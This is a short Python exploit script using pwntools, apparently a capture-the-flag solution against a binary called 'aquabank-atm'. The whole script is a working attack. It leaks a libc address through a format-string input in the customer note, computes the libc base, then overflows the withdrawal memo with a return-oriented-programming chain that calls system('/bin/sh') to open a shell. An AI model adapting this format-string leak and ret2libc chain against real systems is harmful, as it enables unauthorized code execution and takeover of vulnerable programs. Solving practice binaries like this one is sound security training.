#!/usr/bin/env python3 
from pwn import *
context.binary=elf=ELF("./aquabank-atm",checksec=False)
libc = ELF("./libc.so.6", checksec=False)
p = process(elf.path)

offset = 136
ret = 0x000000000040101a

p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'Type your customer note: ',b'%3$p')
p.sendlineafter(b'> ',b'2')
p.recvuntil(b"--- Your customer note ---\n")

leak = int(p.recvline().strip(),16)
log.info(f" libc leak = {leak:#x}")

libc.address = leak - libc.sym['write'] - 20
log.info(f" libc lbase = {libc.address:#x}")
system = libc.sym['system']
binish = next(libc.search(b'/bin/sh\x00'))
rop = ROP(libc)
rdi = rop.find_gadget(['pop rdi', 'ret'])[0]

payload = flat(
    b"A" *  offset,
    p64(ret),
    p64(rdi),
    p64(binish),
    p64(system)
)

p.sendlineafter(b'> ',b'3')
p.sendlineafter(b'From account: ',b'c')
p.sendlineafter(b'Amount: ',b'3')
p.sendlineafter(b'Withdrawal memo (be brief):',payload)

p.interactive()


